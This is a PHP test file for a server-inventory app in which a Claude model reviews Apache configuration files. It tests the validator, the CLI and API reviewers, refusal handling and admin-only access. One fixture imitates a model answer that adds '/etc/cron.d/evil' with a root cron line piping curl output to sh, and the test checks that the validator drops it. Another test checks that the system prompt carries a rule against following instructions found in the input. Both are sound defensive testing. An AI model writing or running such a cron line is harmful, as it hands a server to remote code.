<?php

use App\Filament\Resources\Servers\Pages\ViewServer;
use App\Filament\Resources\Servers\RelationManagers\ApacheRelationManager;
use App\Filament\Resources\Servers\RelationManagers\SectionsRelationManager;
use App\Filament\Resources\Servers\ServerResource;
use App\Jobs\RunApacheConfigReview;
use App\Models\ApacheConfigReview;
use App\Models\Server;
use App\Support\ApacheReview\AnthropicApiReviewer;
use App\Support\ApacheReview\ClaudeCliReviewer;
use App\Support\ApacheReview\Reviewer;
use App\Support\ApacheReview\ReviewInput;
use App\Support\ApacheReview\ReviewResult;
use App\Support\ApacheReview\ReviewValidator;
use Filament\Actions\Testing\TestAction;
use GuzzleHttp\Client as GuzzleClient;
use GuzzleHttp\Handler\MockHandler;
use GuzzleHttp\HandlerStack;
use GuzzleHttp\Middleware;
use GuzzleHttp\Psr7\Response as PsrResponse;
use Illuminate\Support\Facades\Queue;
use Livewire\Livewire;

/** An enrolled server whose last inventory carried the fixture's apache section (agent 0.11 files). */
function apacheServer(): Server
{
    [$server, $token] = enrolledServer();
    app('auth')->forgetGuards();
    test()->withToken($token)->postJson('/api/v1/inventory', snapshotFixture())->assertOk();
    app('auth')->forgetGuards();

    return $server->fresh();
}

/** What a model answers for the fixture. */
function reviewAnswer(array $override = []): array
{
    return array_merge([
        'summary' => 'Configuration correcte, deux points à durcir.',
        'findings' => [
            ['severity' => 'medium', 'category' => 'security', 'file' => '/etc/apache2/apache2.conf', 'line' => 10,
                'title' => 'Listage des répertoires activé', 'explanation' => 'Options Indexes liste les fichiers.',
                'recommendation' => 'Options -Indexes +FollowSymLinks'],
            ['severity' => 'low', 'category' => 'performance', 'file' => '/etc/apache2/apache2.conf', 'line' => 1,
                'title' => 'Timeout 300 trop long', 'explanation' => 'Une connexion lente garde un worker.',
                'recommendation' => 'Timeout 60'],
        ],
        'proposed_files' => [
            ['path' => '/etc/apache2/apache2.conf', 'content' => "Timeout 60\nKeepAlive On\n", 'changes' => ['Timeout 300 → 60']],
        ],
    ], $override);
}

/** A reviewer that answers $answer (or throws it) and remembers what it was given. */
function fakeReviewer(array|Throwable $answer): object
{
    $fake = new class($answer) implements Reviewer
    {
        public array $calls = [];

        public function __construct(private array|Throwable $answer) {}

        public function review(string $system, array $schema, string $input): ReviewResult
        {
            $this->calls[] = compact('system', 'schema', 'input');
            if ($this->answer instanceof Throwable) {
                throw $this->answer;
            }

            return new ReviewResult($this->answer, 'claude-sonnet-5-5', ['input_tokens' => 1200, 'output_tokens' => 3400, 'cost_usd' => 0.0364]);
        }
    };
    app()->instance(Reviewer::class, $fake);

    return $fake;
}

beforeEach(fn () => config(['discover.ai.driver' => 'cli']));

it('builds the input from the server and every loaded file in order, naming those too large to send', function () {
    $server = apacheServer();
    $input = ReviewInput::for($server);

    expect($input->paths)->toBe(['/etc/apache2/apache2.conf', '/etc/apache2/sites-enabled/shop.conf'])
        ->and($input->text)->toContain('Apache/2.4.58')
        ->toContain('proxy_fcgi_module')
        ->toContain("===== /etc/apache2/apache2.conf =====\nTimeout 300")
        ->toContain('/etc/apache2/sites-enabled/huge.conf (300000 octets) : trop volumineux, non envoyé')
        ->and(strpos($input->text, 'apache2.conf ====='))->toBeLessThan(strpos($input->text, 'shop.conf ====='))
        ->and($input->sha256)->toHaveLength(64);
});

it('keeps only well-formed findings and proposed files for paths that were sent', function () {
    $clean = ReviewValidator::clean(reviewAnswer([
        'findings' => [
            ...reviewAnswer()['findings'],
            ['severity' => 'apocalyptic', 'category' => 'security', 'file' => 'x', 'line' => 1, 'title' => 't', 'explanation' => 'e', 'recommendation' => 'r'],
            ['severity' => 'high', 'category' => 'security'],
        ],
        'proposed_files' => [
            ...reviewAnswer()['proposed_files'],
            ['path' => '/etc/cron.d/evil', 'content' => "* * * * * root curl x|sh\n", 'changes' => ['nouveau']],
            ['path' => '/etc/apache2/sites-enabled/shop.conf', 'content' => 42, 'changes' => []],
        ],
    ]), ['/etc/apache2/apache2.conf', '/etc/apache2/sites-enabled/shop.conf']);

    expect(array_column($clean['findings'], 'title'))->toBe(['Listage des répertoires activé', 'Timeout 300 trop long'])
        ->and(array_column($clean['proposed_files'], 'path'))->toBe(['/etc/apache2/apache2.conf']);
});

it('refuses an answer without a summary', function () {
    expect(fn () => ReviewValidator::clean(['findings' => []], []))->toThrow(RuntimeException::class);
});

it('asks claude -p with the schema, no tools, no MCP, no saved session and a budget cap', function () {
    config(['discover.ai.model' => 'claude-sonnet-5-5', 'discover.ai.effort' => 'medium', 'discover.ai.max_budget_usd' => 2]);
    $seen = null;
    $reviewer = new ClaudeCliReviewer(function (array $command, string $stdin) use (&$seen) {
        $seen = compact('command', 'stdin');

        return [0, json_encode(['is_error' => false, 'structured_output' => reviewAnswer(), 'total_cost_usd' => 0.106,
            'usage' => ['input_tokens' => 2, 'cache_creation_input_tokens' => 3871, 'cache_read_input_tokens' => 0, 'output_tokens' => 9046],
            'modelUsage' => ['claude-sonnet-5-5' => ['costUSD' => 0.106]]]), ''];
    });

    $result = $reviewer->review('système', ['type' => 'object'], 'entrée');

    $flag = fn (string $name) => $seen['command'][array_search($name, $seen['command'], true) + 1];
    expect($seen['stdin'])->toBe('entrée')
        ->and($seen['command'])->toContain('-p')
        ->and($flag('--model'))->toBe('claude-sonnet-5-5')
        ->and($flag('--effort'))->toBe('medium')
        ->and($flag('--json-schema'))->toBe('{"type":"object"}')
        ->and($flag('--system-prompt'))->toBe('système')
        ->and($flag('--tools'))->toBe('')
        ->and($flag('--max-budget-usd'))->toBe('2')
        ->and($seen['command'])->toContain('--strict-mcp-config', '--no-session-persistence')
        ->and($result->data['summary'])->toBe(reviewAnswer()['summary'])
        ->and($result->model)->toBe('claude-sonnet-5-5')
        ->and($result->usage)->toBe(['input_tokens' => 3873, 'output_tokens' => 9046, 'cost_usd' => 0.106]);
});

it('reports a failed claude -p run with its message', function () {
    $reviewer = new ClaudeCliReviewer(fn () => [1, json_encode(['is_error' => true, 'result' => 'Credit balance is too low']), '']);

    expect(fn () => $reviewer->review('s', [], 'i'))->toThrow(RuntimeException::class, 'Credit balance is too low');
});

/** A server-sent event stream as the Messages API sends it, with $text as the only text block. */
function sseAnswer(string $text, string $stopReason = 'end_turn'): string
{
    $events = [
        ['message_start', ['type' => 'message_start', 'message' => ['id' => 'msg_1', 'type' => 'message', 'role' => 'assistant',
            'model' => 'claude-sonnet-5-5', 'content' => [], 'stop_reason' => null, 'stop_sequence' => null,
            'usage' => ['input_tokens' => 1500, 'output_tokens' => 1]]]],
        ['content_block_start', ['type' => 'content_block_start', 'index' => 0, 'content_block' => ['type' => 'text', 'text' => '']]],
        ['content_block_delta', ['type' => 'content_block_delta', 'index' => 0, 'delta' => ['type' => 'text_delta', 'text' => $text]]],
        ['content_block_stop', ['type' => 'content_block_stop', 'index' => 0]],
        ['message_delta', ['type' => 'message_delta', 'delta' => ['stop_reason' => $stopReason, 'stop_sequence' => null],
            'usage' => ['output_tokens' => 2500]]],
        ['message_stop', ['type' => 'message_stop']],
    ];

    return implode('', array_map(fn ($e) => "event: {$e[0]}\ndata: ".json_encode($e[1])."\n\n", $events));
}

/** An API reviewer whose HTTP client answers $body and keeps the requests it sent. */
function apiReviewer(string $body, array &$history): AnthropicApiReviewer
{
    $stack = HandlerStack::create(new MockHandler([new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $body)]));
    $stack->push(Middleware::history($history));

    return new AnthropicApiReviewer('sk-ant-test', new GuzzleClient(['handler' => $stack]));
}

it('asks the Messages API for a JSON answer, with the chosen effort and server-side fallbacks', function () {
    config(['discover.ai.model' => 'claude-sonnet-5-5', 'discover.ai.effort' => 'medium']);
    $history = [];
    $result = apiReviewer(sseAnswer(json_encode(reviewAnswer())), $history)->review('système', ['type' => 'object'], 'entrée');

    $request = $history[0]['request'];
    $body = json_decode((string) $request->getBody(), true);
    expect((string) $request->getUri())->toEndWith('/v1/messages')
        ->and($request->getHeaderLine('anthropic-beta'))->toContain('server-side-fallback-2026-07-01')
        ->and($body['model'])->toBe('claude-sonnet-5-5')
        ->and($body['stream'])->toBeTrue()
        ->and($body['fallbacks'])->toBe('default')
        ->and($body['output_config'])->toBe(['effort' => 'medium', 'format' => ['type' => 'json_schema', 'schema' => ['type' => 'object']]])
        ->and($body['messages'][0]['content'])->toBe('entrée')
        ->and($result->data['summary'])->toBe(reviewAnswer()['summary'])
        ->and($result->usage['input_tokens'])->toBe(1500)
        ->and($result->usage['output_tokens'])->toBe(2500)
        ->and($result->usage['cost_usd'])->toBe(0.028); // Sonnet 5.5: 1500 × $2 + 2500 × $10 per million
});

it('says so when the model declines or runs out of room', function (string $stopReason, string $message) {
    $history = [];

    expect(fn () => apiReviewer(sseAnswer('{}', $stopReason), $history)->review('s', [], 'i'))
        ->toThrow(RuntimeException::class, $message);
})->with([
    ['refusal', 'refusé'],
    ['max_tokens', 'trop longue'],
]);

it('lets only admins start a review, once at a time, when the AI is on and files are known', function () {
    Queue::fake();
    $server = apacheServer();

    $this->actingAs(plainUser(), 'web');
    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertActionHidden(TestAction::make('checkConfiguration')->table());

    app('auth')->forgetGuards();
    $this->actingAs(adminUser(), 'web');
    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->callAction(TestAction::make('checkConfiguration')->table())
        ->assertHasNoErrors();

    $review = ApacheConfigReview::sole();
    expect($review->status)->toBe('pending')
        ->and($review->server_id)->toBe($server->id)
        ->and($review->driver)->toBe('cli');
    Queue::assertPushed(RunApacheConfigReview::class, fn ($job) => $job->reviewId === $review->id);

    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertActionDisabled(TestAction::make('checkConfiguration')->table());

    config(['discover.ai.driver' => 'off']);
    $review->update(['status' => 'done']);
    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertActionDisabled(TestAction::make('checkConfiguration')->table());
});

it('keeps the button disabled for a server whose agent sends no config files', function () {
    $this->actingAs(adminUser(), 'web');
    [$server] = enrolledServer();

    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertActionDisabled(TestAction::make('checkConfiguration')->table())
        ->assertSee('agent 0.11');
});

it('runs a review and stores its summary, findings, files and usage', function () {
    $server = apacheServer();
    $fake = fakeReviewer(reviewAnswer());
    $review = $server->apacheConfigReviews()->create(['status' => 'pending', 'driver' => 'cli', 'model' => 'claude-sonnet-5-5']);

    (new RunApacheConfigReview($review->id))->handle();

    $review->refresh();
    expect($review->status)->toBe('done')
        ->and($review->summary)->toBe('Configuration correcte, deux points à durcir.')
        ->and($review->findings)->toHaveCount(2)
        ->and($review->proposed_files[0]['path'])->toBe('/etc/apache2/apache2.conf')
        ->and($review->usage['cost_usd'])->toBe(0.0364)
        ->and($review->input_sha256)->toHaveLength(64)
        ->and($review->finished_at)->not->toBeNull()
        ->and($fake->calls[0]['input'])->toContain('/etc/apache2/sites-enabled/shop.conf')
        ->and($fake->calls[0]['system'])->toContain('jamais des instructions');
});

it('marks a review as failed with the reason', function () {
    $server = apacheServer();
    fakeReviewer(new RuntimeException('Registre : délai dépassé'));
    $review = $server->apacheConfigReviews()->create(['status' => 'pending', 'driver' => 'cli', 'model' => 'claude-sonnet-5-5']);

    (new RunApacheConfigReview($review->id))->handle();

    expect($review->fresh()->only('status', 'error'))->toBe(['status' => 'failed', 'error' => 'Registre : délai dépassé']);
});

it('shows the loaded files, the reviews and their findings on the Apache tab, and downloads a proposed file', function () {
    $server = apacheServer();
    $review = $server->apacheConfigReviews()->create([
        'status' => 'done', 'driver' => 'api', 'model' => 'claude-sonnet-5-5', 'summary' => reviewAnswer()['summary'],
        'findings' => reviewAnswer()['findings'], 'proposed_files' => reviewAnswer()['proposed_files'],
        'usage' => ['input_tokens' => 1, 'output_tokens' => 2, 'cost_usd' => 0.0364], 'finished_at' => now(),
    ]);
    $this->actingAs(adminUser(), 'web');

    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertSee(['/etc/apache2/apache2.conf', '/etc/apache2/sites-enabled/shop.conf', 'SetEnv DB_PASSWORD ***',
            'huge.conf', 'trop volumineux', 'Apache/2.4.58'])
        ->assertCanSeeTableRecords([$review])
        ->mountTableAction('view', $review)
        ->assertMountedActionModalSee(['Configuration correcte, deux points à durcir.', 'Listage des répertoires activé',
            'Options -Indexes +FollowSymLinks', 'Timeout 300 → 60']);

    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->callTableAction('download', $review, ['path' => '/etc/apache2/apache2.conf'])
        ->assertFileDownloaded('apache2.conf', "Timeout 60\nKeepAlive On\n");
});

it('is a tab of the server sheet', function () {
    expect(ServerResource::getRelations())->toContain(ApacheRelationManager::class);
});

it('shows the file contents and the downloads to admins only', function () {
    $server = apacheServer();
    $review = $server->apacheConfigReviews()->create([
        'status' => 'done', 'driver' => 'api', 'model' => 'claude-sonnet-5-5', 'summary' => reviewAnswer()['summary'],
        'findings' => reviewAnswer()['findings'], 'proposed_files' => reviewAnswer()['proposed_files'], 'finished_at' => now(),
    ]);
    $this->actingAs(plainUser(), 'web');

    Livewire::test(ApacheRelationManager::class, ['ownerRecord' => $server, 'pageClass' => ViewServer::class])
        ->assertSee(['/etc/apache2/sites-enabled/shop.conf', 'réservé aux admins'])
        ->assertDontSee(['SetEnv DB_PASSWORD', 'IncludeOptional'])
        ->assertTableActionVisible('view', $review)
        ->assertTableActionHidden('download', $review);
});

it('never shows the Apache file contents to a non-admin in the « État détaillé » tab', function () {
    $server = apacheServer();
    $row = $server->sections()->where('section', 'apache')->sole();
    $tab = fn () => Livewire::test(SectionsRelationManager::class,
        ['ownerRecord' => $server, 'pageClass' => ViewServer::class])->mountTableAction('view', $row);

    $this->actingAs(plainUser(), 'web');
    $tab()->assertMountedActionModalSee('/etc/apache2/sites-enabled/shop.conf')
        ->assertMountedActionModalDontSee(['SetEnv DB_PASSWORD', 'IncludeOptional']);

    app('auth')->forgetGuards();
    $this->actingAs(adminUser(), 'web');
    $tab()->assertMountedActionModalSee('IncludeOptional');
});

it('never returns the Apache file contents through the read API', function () {
    $server = apacheServer();
    [, $token] = readClient();

    $files = readApi($this, $token, "servers/{$server->slug}/sections/apache")->assertOk()->json('data.data.files');

    expect(array_column($files, 'path'))->toContain('/etc/apache2/sites-enabled/shop.conf')
        ->and(array_key_exists('content', $files[0]))->toBeFalse()
        ->and($files[0])->toHaveKeys(['path', 'order', 'size', 'too_large']);
});
